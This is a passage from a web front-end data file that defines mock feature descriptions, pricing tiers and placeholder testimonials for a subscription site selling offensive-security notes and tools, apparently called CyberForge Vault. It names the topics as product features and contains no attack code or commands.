    desc: "Deduplicated, high-frequency wordlists for LFI, SSTI, SQLi WAF bypasses, and AD Template names.",
    icon: "Cpu"
  },
  {
    title: "Active Directory & Red Team Lab Notes",
    desc: "In-depth AD CS ESC1-ESC8 exploitation chains, Kerberos delegation cheatsheets, and C2 infrastructure setups.",
    icon: "Zap"
  },
  {
    title: "Lifetime Vault Updates",
    desc: "New research, custom tools, and engagement notes added weekly at no additional cost.",
    icon: "Sparkles"
  },
  {
    title: "Private Discord & Research Access",
    desc: "Direct communication with Senior Red Teamers and OffSec researchers.",
    icon: "MessageSquare"
  }
];

export const MOCK_PRICING_PLANS = [
  {
    id: "free",
    name: "Free Vault Access",
    price: "$0",
    period: "forever",
    description: "Ideal for basic reference, open cheat sheets, and fundamental Linux/Network notes.",
    isPopular: false,
    ctaText: "Current Plan",
    ctaLink: "/vault",
    features: [
      "Access to 120+ Free Notes & Cheat Sheets",
      "Basic Reverse Shell One-Liner Generator",
      "Public Search & Category Filters",
      "Community Discussion Access",
    ],
    disabledFeatures: [
      "Exclusive Custom Scripts & Tools",
      "Red Team & EDR Evasion Memory Notes",
      "Custom Fuzzing Wordlists Bundle",
      "AD CS & Kerberos Deep Matrix",
      "Direct Script Download Packages"
    ]
  },
  {
    id: "pro-monthly",
    name: "Vault Pass Monthly",
    price: "$19",
    period: "per month",
    description: "Full unlimited access to every note, custom script, and payload collection.",
    isPopular: true,
    ctaText: "Upgrade to Vault Pass",
    ctaLink: "/pricing",
    features: [
      "Unrestricted Access to ALL 540+ Vault Resources",
      "Download all Python, C# & PowerShell Scripts",
      "Complete Payloads & Custom Wordlist Packages",
      "Red Team EDR Evasion & AMSI/ETW Patch Harnesses",
      "Active Directory & AD CS Exploit Matrix",
      "New Research & Script Updates Weekly",
      "Private Discord Research Channel"
    ],
    disabledFeatures: []
  },
  {
    id: "lifetime",
    name: "Lifetime Pass",
    price: "$199",
    period: "one-time payment",
    description: "Pay once and get lifetime access to all current and future OffSec research.",
    isPopular: false,
    ctaText: "Get Lifetime Access",
    ctaLink: "/pricing",
    features: [
      "Everything in Vault Pass Monthly",
      "Lifetime Updates Forever (No Subscriptions)",
      "Exclusive VIP Badge in Research Community",
      "Direct 1-on-1 Q&A with Senior Red Team Curator",
      "Early Access to Zero-Day Engagement Writeups"
    ],
    disabledFeatures: []
  }
];

export const MOCK_TESTIMONIALS = [
  {
    id: "t1",
    name: "David K., OSCP / CRTE",
    role: "Senior Penetration Tester",
    company: "Tier 1 MSSP",
    avatar: "https://images.unsplash.com/photo-1507003211169-0a1dd7228f2d?w=120&auto=format&fit=crop&q=80",
    quote: "CyberForge Vault replaced my scattered local Obsidian notes. The Kerberos and AD CS Cypher queries alone saved me hours during a recent internal Red Team assessment.",
  },
  {
    id: "t2",
    name: "Elena Rostova",
    role: "Offensive Security Consultant",
    company: "RedTeam Partners",
    avatar: "https://images.unsplash.com/photo-1573496359142-b8d87734a5a2?w=120&auto=format&fit=crop&q=80",
    quote: "The Python recon scripts and custom fuzzing bundles are gold. No fluff, no generic tutorials — just high-grade OffSec assets built by someone who actually does the work.",
  },
  {
    id: "t3",
    name: "Marcus Thorne, OSEP",
    role: "Lead Red Teamer",
    company: "FinTech Security",
    avatar: "https://images.unsplash.com/photo-1500648767791-00dcc994a43e?w=120&auto=format&fit=crop&q=80",
    quote: "The AMSI/ETW memory patching harnesses and AWS IAM escalation paths are updated regularly. Essential tool for anyone serious about offensive security.",
  }
];
